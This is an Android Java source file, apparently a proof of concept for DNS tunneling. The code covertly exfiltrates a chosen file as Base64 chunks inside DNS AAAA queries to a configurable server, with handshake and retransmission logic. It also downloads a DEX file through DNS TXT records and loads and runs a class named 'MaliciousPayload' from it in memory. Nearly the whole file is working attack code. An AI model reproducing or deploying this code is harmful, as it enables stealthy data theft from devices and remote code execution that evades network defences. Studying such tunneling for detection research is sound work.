package com.example.android_dns_tunneling_poc;

import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Bundle;
import android.util.Base64;
import android.util.Log;
import android.widget.Button;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.Switch;
import android.widget.Toast;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;
import androidx.appcompat.widget.Toolbar;

import java.io.File;
import java.io.FileNotFoundException;
import java.io.FileOutputStream;
import java.io.IOException;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.nio.ByteBuffer;
import java.nio.charset.StandardCharsets;
import java.util.HashSet;
import java.util.List;
import java.util.Set;

import dalvik.system.DexClassLoader;
import dalvik.system.InMemoryDexClassLoader;


public class MainActivity extends AppCompatActivity {
    private static final String TAG = "DNS-TUNNELING-MAIN-ACTIVITY";
    private Button sendRequestButton;
    private Button fileSelectButton;
    private Switch encodeMessage;
    private CheckBox aType;
    private CheckBox txtType;
    private CheckBox aaaaType;
    private EditText dnsServerIp;
    private EditText dnsServerPort;
    private EditText dnsServerDomain;
    private EditText dnsServerMessage;
    private final Assembler assembler = new Assembler();
    private Uri selectedFileUri = null;


    @Override

    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Toolbar toolbar = findViewById(R.id.toolbar);
        setSupportActionBar(toolbar);

        initializeUI();
    }

    private void initializeUI(){
        sendRequestButton = findViewById(R.id.send_request_button);
        fileSelectButton = findViewById(R.id.file_selector_button);
        encodeMessage = findViewById(R.id.encode_message_switch);
        aType = findViewById(R.id.aType_checkbox);
        txtType = findViewById(R.id.txtType_checkbox);
        aaaaType = findViewById(R.id.aaaaType_checkbox);


        dnsServerIp = findViewById(R.id.dns_server_ip_edittext);
        dnsServerPort = findViewById(R.id.dns_server_port_edittext);
        dnsServerDomain = findViewById(R.id.dns_server_domain_edittext);
        dnsServerMessage = findViewById(R.id.dns_server_edittext);


        aType.setChecked(true);
        encodeMessage.setChecked(true);

        dnsServerIp.setText(R.string.dns_server_ip_default);
        dnsServerPort.setText(R.string.dns_server_port_default);
        dnsServerDomain.setText(R.string.dns_server_domain_default);
        dnsServerMessage.setText(R.string.message_default);

        fileSelectButton.setOnClickListener(v -> filePickerLauncher.launch("*/*"));
        sendRequestButton.setOnClickListener(v -> startDnsExfiltration());
    }

    private void startDnsExfiltration() {
        String serverIp = dnsServerIp.getText().toString().trim();
        String domain = dnsServerDomain.getText().toString().trim();
        String message = dnsServerMessage.getText().toString().trim();
        int port = Integer.parseInt(dnsServerPort.getText().toString().trim());

        if(aType.isChecked()) {
            new Thread( () -> {
                sendSingleMessage(message, domain ,serverIp, port);
            }).start();
        }

        else if(txtType.isChecked()) {
            int expectedPackages = 28;
            Log.d(TAG, "Starting chunks request");
            for(int i = 0; i < expectedPackages; i++){
                final int chunkId = i;
                new Thread( () -> {
                    // Mudar para o nome do cenário -> infiltrate -> receive file data
                    requestChunk(chunkId, domain ,serverIp, port);
                }).start();
                try {
                    Thread.sleep(100);
                } catch (InterruptedException e) {
                    throw new RuntimeException(e);
                }
            }
        }

        else if(aaaaType.isChecked()) {
            new Thread( () -> {
                // 1. FILE SELECTION
                if (selectedFileUri == null) {
                    runOnUiThread(() -> Toast.makeText(this, "Select a file first", Toast.LENGTH_SHORT).show());
                    return;
                }
                String fileName = FileUtils.getFileName(this, selectedFileUri);
                byte[] fileBytes = FileUtils.getBytesFromUri(this, selectedFileUri);
                if (fileBytes.length == 0) {
                    Log.d(TAG, "Empty file or read error");
                    return;
                }
                Log.d(TAG, "read file: " + fileName + " (" + fileBytes.length + "bytes)");
                exfiltrateFile(serverIp, port, domain);
            }).start();
        }
    }

    public void exfiltrateFile(String serverIp, int port, String domain) {
        new Thread(() ->{

            String fileName = FileUtils.getFileName(this, selectedFileUri);
            byte[] fileBytes = FileUtils.getBytesFromUri(this, selectedFileUri);

            if (fileBytes.length == 0) {
                Log.d(TAG, "Empty file or read error");
                return;
            }

            Log.d(TAG, "read file: " + fileName + " (" + fileBytes.length + "bytes)");

            // 3 bytes -> 4 bytes (base64)
            // Dns label limits is 63 so the largest split we can send is 47. IDK why you need to subtract 2 and reach in 45
            List<byte[]> chunks = FileUtils.prepareSequencedBytesChunks(fileBytes, 45);
            int totalChunks = chunks.size();

            Log.i(TAG, "Iniciando exfiltração: " + totalChunks + " chunks.");

            // 2. HANDSHAKE (INIT)
            String initCmd = "INIT:" + fileName + ":" + totalChunks;
            if (!sendControlCommand(initCmd, domain, serverIp, port, "127.0.0.1")) {
                runOnUiThread(() -> Toast.makeText(this, "Falha no Handshake com o servidor!", Toast.LENGTH_LONG).show());
                return;
            }

            // 3. LOOP DE ENVIO COM RETRANSMISSÃO
            Set<Integer> confirmedChunks = new HashSet<>();
            int maxRetries = 3;
            int attempt = 0;

            while (confirmedChunks.size() < totalChunks && attempt < maxRetries) {
                attempt++;
                Log.d(TAG, "Rodada de envio " + attempt + ". Confirmados: " + confirmedChunks.size() + "/" + totalChunks);

                for (int i = 0; i < totalChunks; i++) {
                    if (confirmedChunks.contains(i))
                        continue;

                    byte[] chunk = chunks.get(i);
                    boolean sentAndConfirmed = sendChunkBlocking(chunk, domain, serverIp, port);

                    if (sentAndConfirmed) {
                        confirmedChunks.add(i);
                        // A lógica de burst / linear / random poderia ficar aqui
                        //Thread.sleep(20);
                    } else {
                        Log.w(TAG, "Chunk " + i + " falhou ou timeout.");
                    }
                }
            }

            // 4. FINALIZAÇÃO
            if (confirmedChunks.size() == totalChunks) {
                sendControlCommand("FINISH", domain, serverIp, port, "127.0.0.2");
                runOnUiThread(() -> Toast.makeText(this, "Exfiltration completed successfully!", Toast.LENGTH_LONG).show());
            }
            else {
                Log.e(TAG, "Falha: Não foi possível enviar todos os chunks após " + maxRetries + " tentativas.");
                runOnUiThread(() -> Toast.makeText(this, "Erro: Pacotes perdidos.", Toast.LENGTH_LONG).show());
            }

        }).start();
    }

    public void sendSingleMessage(String message, String domain,String serverIp, int port){
        new Thread(() ->{
            try{
                // Codificação da mensagem
                String finalMessage = message;
                if(encodeMessage.isChecked()) {
                    finalMessage = Base64.encodeToString(message.getBytes(StandardCharsets.UTF_8), Base64.URL_SAFE | Base64.NO_WRAP);
                }

                // Criação do pacote
                DnsPacket dnsQueryPacket = new DnsPacket();
                dnsQueryPacket.addQuestion(finalMessage + "." + domain, DnsConstants.TYPE_A);
                byte[] requestBytes = dnsQueryPacket.toBytes();

                // Envio e Recebimento UDP
                DatagramSocket socket = new DatagramSocket();
                socket.setSoTimeout(5000);
                InetAddress address = InetAddress.getByName(serverIp);

                DatagramPacket sendPacket = new DatagramPacket(requestBytes, requestBytes.length, address, port);
                socket.send(sendPacket);

                byte[] buffer = new byte[1024];
                DatagramPacket responsePacket = new DatagramPacket(buffer, buffer.length);
                socket.receive(responsePacket);

                Log.d(TAG, "Response received: " + responsePacket.getLength() + " bytes");

                // Parsing
                byte[] rawResponse = new byte[responsePacket.getLength()];
                System.arraycopy(buffer, 0, rawResponse, 0, responsePacket.getLength());
                DnsResponse dnsResponse = new DnsResponse(rawResponse);
                socket.close();

                // Processamento da resposta
                for(DnsResponse.DnsRecord record : dnsResponse.getAnswers()){
                    if(record.type == DnsConstants.TYPE_A){
                        Log.d(TAG, "Data : " + record.data + " --- Type : " + record.type + " --- TTL : " + record.ttl);
                    }
                    runOnUiThread(() ->
                            Toast.makeText(MainActivity.this, "IP Recebido: " + record.data, Toast.LENGTH_LONG).show()
                    );
                }

            } catch (Exception e){
                Log.e(TAG, "Erro na requisição de mensagem simples: " + e.getMessage());
            }
        }).start();
    }

    private void requestChunk(int chunkId, String domain, String serverIp, int port) {
        try {
            // Criação do pacote
            DnsPacket dnsQueryPacket = new DnsPacket();
            dnsQueryPacket.addQuestion(chunkId + "." + domain, DnsConstants.TYPE_TXT);
            byte[] requestBytes = dnsQueryPacket.toBytes();

            // Envio e Recebimento UDP
            DatagramSocket socket = new DatagramSocket();
            socket.setSoTimeout(5000);
            InetAddress address = InetAddress.getByName(serverIp);

            DatagramPacket sendPacket = new DatagramPacket(requestBytes, requestBytes.length, address, port);
            socket.send(sendPacket);

            byte[] buffer = new byte[1024];
            DatagramPacket responsePacket = new DatagramPacket(buffer, buffer.length);
            socket.receive(responsePacket);

            // Parsing
            byte[] rawResponse = new byte[responsePacket.getLength()];
            System.arraycopy(buffer, 0, rawResponse, 0, responsePacket.getLength());
            DnsResponse dnsResponse = new DnsResponse(rawResponse);
            socket.close();

            // Processamento da resposta
            processDnsResponseTypeTxt(dnsResponse);

        } catch (Exception e) {
            Log.e(TAG, "Erro na requisição chunk " + chunkId + ": " + e.getMessage());
        }
    }

    private void processDnsResponseTypeTxt(DnsResponse response){
        for(DnsResponse.DnsRecord record : response.getAnswers()) {
            assembler.processPayload(record.data);
            synchronized (assembler) {
                if (assembler.isComplete()) {
                    byte[] finalFileBytes = assembler.assemble();
                    if (finalFileBytes != null) {
                        //rebuildAndSaveImage(finalFileBytes);
                        //testLoadDexWithFile();
                        loadDexInMemory(finalFileBytes);
                        assembler.reset();
                    }
                }
            }
        }
    }

    private void loadDexInMemory(byte[] dexBytes) {

        File dumpFile = new File(getFilesDir(), "dumped_payload.dex");
        try {
            FileOutputStream fos = new FileOutputStream(dumpFile);
            fos.write(dexBytes);
            //Log.d(TAG, "DEX salvo em: " + dumpFile.getAbsolutePath());
        } catch (FileNotFoundException e) {
            throw new RuntimeException(e);
        } catch (IOException e) {
            throw new RuntimeException(e);
        }

        try{
            InMemoryDexClassLoader loader = new InMemoryDexClassLoader(
                    ByteBuffer.wrap(dexBytes),
                    getClass().getClassLoader()
            );
            Class<?> clazz = null;
            try{
                clazz = loader.loadClass("MaliciousPayload");
            } catch (ClassNotFoundException e) {
                Log.d(TAG, "Classe não encontrada");
                return;
            }
            Method method = null;
            try {
                method = clazz.getMethod("main", String[].class);
            } catch (NoSuchMethodException e) {
                Log.d(TAG, "Método não encontrado");
            }

            method.invoke(null, (Object) new String[]{});

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void testLoadDexWithFile() {
        File classesDexFile = new File(getFilesDir(), "classes.dex");

        if (!classesDexFile.exists()) {
            Log.d(TAG, "Arquivo não encontrado em: " + classesDexFile.getAbsolutePath());
            return;
        }
        Log.d(TAG, "Arquivo .dex encontrado com " + classesDexFile.length() + " bytes");
        if(!classesDexFile.setReadOnly()){
            Log.d(TAG, "Erro ao definir arquivo somente como leitura");
        }

        File optimezedDir = getDir("dex_opt", MODE_PRIVATE);

        DexClassLoader classLoader = new DexClassLoader(
                classesDexFile.getAbsolutePath(),
                optimezedDir.getAbsolutePath(),
                null,
                getClass().getClassLoader()
        );

        String className = "MaliciousPayload";

        Log.d(TAG, "Tentando carregar a classe: " + className);

        Class<?> loadedClass = null;
        try {
            loadedClass = classLoader.loadClass(className);
        } catch (ClassNotFoundException e) {
            Log.d(TAG, "Falha ao carregar a classe: " + className);
            return;
        }
        Log.d(TAG, "Classe carregada com sucesso");

        Method methodMain = null;
        try {
            methodMain = loadedClass.getMethod("main", String[].class);
        } catch (NoSuchMethodException e) {
            Log.d(TAG, "Falha ao encontrar o metodo: main");
            return;
        }

        try {
            methodMain.invoke(null, (Object) new String[]{});
        } catch (IllegalAccessException | InvocationTargetException e) {
            e.printStackTrace();
        }

    }

    private void rebuildAndSaveImage(byte[] imageBytes) {
        Bitmap bitmap = BitmapFactory.decodeByteArray(imageBytes, 0, imageBytes.length);
        if (bitmap != null) {
            FileUtils.saveBitmapToGallery(this, bitmap, "DnsExfiltrated");

            Log.d(TAG, "Image reconstructed and stored");
            runOnUiThread(() ->
                    Toast.makeText(MainActivity.this, "Imagem remontada e salva!", Toast.LENGTH_LONG).show()
            );
        } else {
            Log.e(TAG, "Falha ao decodificar Bitmap");
        }
    }

    private boolean sendControlCommand(String command, String domain, String serverIp, int port, String expectedIp) {
        try {
            String payload = Base64.encodeToString(command.getBytes(StandardCharsets.UTF_8), Base64.URL_SAFE | Base64.NO_WRAP);

            DnsPacket packet = new DnsPacket();
            packet.addQuestion(payload + "." + domain, DnsConstants.TYPE_A);

            return sendUdpAndWaitResponse(packet.toBytes(), serverIp, port, expectedIp, DnsConstants.TYPE_A);
        } catch (Exception e) {
            return false;
        }
    }

    private boolean sendChunkBlocking(byte[] chunk, String domain, String serverIp, int port) {
        try {
            String payload = Base64.encodeToString(chunk, Base64.URL_SAFE | Base64.NO_WRAP);

            DnsPacket packet = new DnsPacket();
            packet.addQuestion(payload + "." + domain, DnsConstants.TYPE_AAAA);

            // Esperamos que o servidor responda ::1 (0:0:0:0:0:0:0:1) se recebeu
            // Nota: A representação string do InetAddress para IPv6 pode variar (compactada ou full).
            // O servidor python está mandando "::1". O Java pode interpretar como "0:0:0:0:0:0:0:1".
            // Vamos checar de forma flexível.
            return sendUdpAndWaitResponse(packet.toBytes(), serverIp, port, ":1", DnsConstants.TYPE_AAAA);
        } catch (Exception e) {
            return false;
        }
    }

    private boolean sendUdpAndWaitResponse(byte[] requestBytes, String serverIp, int port, String expectedContent, int expectedType) {
        DatagramSocket socket = null;
        try {
            socket = new DatagramSocket();
            socket.setSoTimeout(2000);
            InetAddress address = InetAddress.getByName(serverIp);

            DatagramPacket sendPacket = new DatagramPacket(requestBytes, requestBytes.length, address, port);
            socket.send(sendPacket);

            byte[] buffer = new byte[1024];
            DatagramPacket responsePacket = new DatagramPacket(buffer, buffer.length);
            socket.receive(responsePacket);

            // Parse
            byte[] rawResponse = new byte[responsePacket.getLength()];
            System.arraycopy(buffer, 0, rawResponse, 0, responsePacket.getLength());
            DnsResponse dnsResponse = new DnsResponse(rawResponse);

            for(DnsResponse.DnsRecord record : dnsResponse.getAnswers()){
                if(record.type == expectedType && record.data.contains(expectedContent)){
                    return true;
                }
                // Tratamento especial para IPv6 ::1 vs 0:0:0:0:0:0:0:1
                if(expectedType == DnsConstants.TYPE_AAAA && (record.data.equals("::1") || record.data.equals("0:0:0:0:0:0:0:1"))) {
                    return true;
                }
            }

        } catch (java.net.SocketTimeoutException e) {
            return false; // Timeout, pacote perdido
        } catch (Exception e) {
            Log.e(TAG, "Erro de socket: " + e.getMessage());
        } finally {
            if (socket != null && !socket.isClosed()) {
                socket.close();
            }
        }
        return false;
    }

    private final ActivityResultLauncher<String> filePickerLauncher = registerForActivityResult(
            new ActivityResultContracts.GetContent(),
            uri -> {
                if (uri != null) {
                    selectedFileUri = uri;
                    String filename = FileUtils.getFileName(this, uri);
                    Toast.makeText(this, "Selected file: " + filename, Toast.LENGTH_SHORT).show();
                }
            }
    );

}
